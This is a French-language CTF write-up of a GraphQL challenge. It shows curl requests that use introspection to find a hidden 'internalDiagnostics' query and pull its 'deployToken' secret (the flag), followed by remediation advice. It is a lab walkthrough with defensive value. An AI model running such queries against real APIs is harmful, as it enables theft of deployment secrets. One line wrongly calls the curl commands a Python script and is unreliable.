---
title: "HackTheWeb CTF 2026 : Mapped (Web, GraphQL)"
description: "L'introspection révèle une requête interne qui fuit un jeton de déploiement."
date: 2026-12-10 16:30:00 +0000
categories: [Writeups, HackTheWeb CTF 2026]
hidden: true
tags: [ctf, hacktheweb, web, graphql, introspection]
---

## Résumé du challenge

| Attribut | Détails |
|:---|:---|
| **Événement** | [HackTheWeb CTF 2026](https://peshawarpentesters.org/) |
| **Catégorie** | Web / Introspection GraphQL |
| **Difficulté** | Facile (100 pts) |
| **Plateforme** | WebVerse Labs |
| **Flag** | `WEBVERSE{ea25e52c3caa9cd53be81ba457c972c3}` |
| **Résolu par** | **0xR3v3ng3r** |

---

![Mapped : aperçu](/assets/img/posts/hacktheweb/hacktheweb-mapped-01-brief.svg){: .shadow .rounded-10 }


### Introspection GraphQL exposant une requête interne

**Présentation.** Mapped est l'issue tracker « Trackline », entièrement servi par **un seul
endpoint GraphQL**. Briefing : *« the API is proud of being self-describing. It describes a little
more than the team meant to ship. »* - l'introspection est activée et révèle plus que prévu.

**Reconnaissance.** On confirme l'endpoint puis on interroge le schéma via l'introspection :

```bash
curl -s "$BASE/graphql" -H 'content-type: application/json' \
 --data '{"query":"{__schema{queryType{name} types{name fields{name}}}}"}'
```

La réponse liste les types et, surtout, les champs de la racine `Query` :

```json
"Query": [ {"name":"issues"}, {"name":"issueById"}, {"name":"projects"},
           {"name":"internalDiagnostics"} ]
"Diagnostics": [ {"name":"buildSha"}, {"name":"region"}, {"name":"uptimeSeconds"},
                 {"name":"schemaVersion"}, {"name":"deployToken"} ]
```

**Analyse de la vulnérabilité.** Une requête **`internalDiagnostics`** non documentée renvoie un
type `Diagnostics` comprenant un champ **`deployToken`** - typiquement un secret. Rien ne restreint
l'accès à ce champ : l'introspection le révèle et aucun contrôle d'autorisation ne protège le
resolver.

**Exploitation.** Il suffit de demander le champ :

```bash
curl -s "$BASE/graphql" -H 'content-type: application/json' \
 --data '{"query":"{internalDiagnostics{deployToken}}"}'
# {"data":{"internalDiagnostics":{"deployToken":"WEBVERSE{...}"}}}
```

**Exploit.** Le code ci-dessus constitue l'exploit complet de ce challenge (bibliotheque standard de Python uniquement).

**Flag :** `WEBVERSE{ea25e52c3caa9cd53be81ba457c972c3}`

**Logique de la faille.** GraphQL expose par défaut son schéma complet via l'introspection, ce qui
est pratique en développement mais transforme toute fonctionnalité « cachée » en fonctionnalité
publiquement découvrable. Ici, le développeur a ajouté une requête d'administration
(`internalDiagnostics`) en supposant que, puisqu'elle n'est pas dans l'UI, personne ne la trouverait
- c'est de la sécurité par l'obscurité. Dès que l'introspection est active, « non lié dans
l'interface » ne veut pas dire « inaccessible » : un attaquant lit le schéma et appelle directement
le resolver, qui n'applique aucun contrôle d'accès.

**Remédiation.** Désactiver l'introspection en production (et le mode « GraphiQL/playground »).
Surtout, ne pas compter sur l'obscurité : chaque resolver sensible doit appliquer une
**autorisation explicite** (rôle admin requis pour `internalDiagnostics`), et les secrets comme un
`deployToken` ne devraient jamais être exposés via l'API applicative. On sépare la surface
d'administration de la surface publique (endpoint/scope distinct), on applique une allowlist de
requêtes (persisted queries) quand c'est possible, et on traite le schéma comme une donnée sensible.


![Mapped : exécution](/assets/img/posts/hacktheweb/hacktheweb-mapped-02-run.svg){: .shadow .rounded-10 }

---

*Challenge résolu par **0xR3v3ng3r***
